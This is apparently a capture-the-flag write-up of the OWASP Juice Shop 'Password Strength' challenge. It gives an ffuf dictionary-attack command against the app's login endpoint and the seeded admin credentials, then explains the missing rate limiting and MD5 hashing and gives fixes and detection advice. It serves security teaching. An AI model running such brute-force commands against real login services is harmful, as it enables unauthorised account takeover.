# Password Strength

| Category | Difficulty | OWASP Top 10 (2021) | CWE | CVSS 3.1 |
|---|---|---|---|---|
| Broken Authentication | ⭐⭐ | A07 Identification and Authentication Failures | [CWE-307](https://cwe.mitre.org/data/definitions/307.html), [CWE-521](https://cwe.mitre.org/data/definitions/521.html) | 9.8 Critical · `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |

> **TL;DR:** The admin's password is `admin123`, a very common password, and the login endpoint has no rate limiting. A dictionary attack with `ffuf` and `rockyou.txt` finds it in seconds.

## My approach

I already knew the admin email (`admin@juice-sh.op`) from [Login Admin](../injection/login-admin.md). I pointed `ffuf` at the login endpoint with the `rockyou.txt` wordlist in the password position and filtered for the `200` response. It found `admin123` in a few seconds. The server never slowed me down, blocked me, or showed a CAPTCHA.

## Exploit

```bash
ffuf -w /usr/share/wordlists/rockyou.txt \
  -u http://localhost:3000/rest/user/login \
  -X POST -H "Content-Type: application/json" \
  -d '{"email":"admin@juice-sh.op","password":"FUZZ"}' \
  -mc 200 -t 40
```

`FUZZ` is replaced by each password in the list. A wrong password returns `401` (hidden); the correct one returns `200` with a token (`-mc 200` shows only that). Then log in normally with the found password.

## Two separate failures

This challenge is really **two** vulnerabilities, and the fix needs both:

### 1. A weak password (CWE-521)

[`data/static/users.yml`](https://github.com/juice-shop/juice-shop/blob/3869057efb96c296a5ede7999c6f522b4c2075fa/data/static/users.yml) seeds the admin with:

```yaml
email: admin
password: 'admin123'
role: 'admin'
```

`admin123` appears in essentially every password wordlist, so it falls to a dictionary attack almost immediately. No password policy stops an admin from choosing it.

### 2. No rate limiting on login (CWE-307)

The login route has **no throttling**:
[`server.ts#L633`](https://github.com/juice-shop/juice-shop/blob/3869057efb96c296a5ede7999c6f522b4c2075fa/server.ts#L633)

```ts
app.post('/rest/user/login', login())
```

The app *does* import `express-rate-limit` and applies it to a few other routes (e.g. `/rest/user/reset-password` at [`server.ts#L373`](https://github.com/juice-shop/juice-shop/blob/3869057efb96c296a5ede7999c6f522b4c2075fa/server.ts#L373)) — but **not** to login. So an attacker can try unlimited passwords as fast as the server answers.

Either failure alone is bad; together they make admin takeover trivial. A strong password with no rate limiting is still brute-forceable given time; a weak password behind strict rate limiting is far harder to reach. Defence in depth means fixing both.

## Bonus finding: weak password hashing

While reading the source I noticed passwords are hashed with **unsalted MD5**:
[`lib/insecurity.ts#L41`](https://github.com/juice-shop/juice-shop/blob/3869057efb96c296a5ede7999c6f522b4c2075fa/lib/insecurity.ts#L41)

```ts
export const hash = (data: string) => crypto.createHash('md5').update(data).digest('hex')
```

MD5 is fast and unsalted, so if an attacker ever gets the hashes (e.g. via SQL injection), they can crack them offline at billions of guesses per second. This isn't needed for *this* challenge, but it's the same weakness behind the "crack the hash" challenges later.

## Fix

**Password strength:**
- Enforce a password policy (length, not in a breached-password list). Check new passwords against a service like Have I Been Pwned's k-anonymity API.
- Never ship default or weak credentials; force a change on first use.

**Anti-automation:**
- **Rate-limit the login endpoint** per IP and per account.
  ```diff
  - app.post('/rest/user/login', login())
  + app.post('/rest/user/login', rateLimit({ windowMs: 15*60*1000, max: 10 }), login())
  ```
- Add exponential backoff or temporary lockout after repeated failures, and a CAPTCHA once failures spike.
- Offer (or require) multi-factor authentication for privileged accounts, so a guessed password isn't enough on its own.

**Hashing (defence in depth):** replace MD5 with a slow, salted algorithm (bcrypt, scrypt or Argon2).

## Detection

A burst of failed logins for one account, or many accounts from one IP, is the signature of a brute-force attack. It's highly detectable **if** you log authentication failures and alert on the rate, which ties back to the [Exposed Metrics](../observability-failures/exposed-metrics.md) category: monitoring is only useful if someone watches it. Rate limiting both **stops** the attack and **creates** the signal.
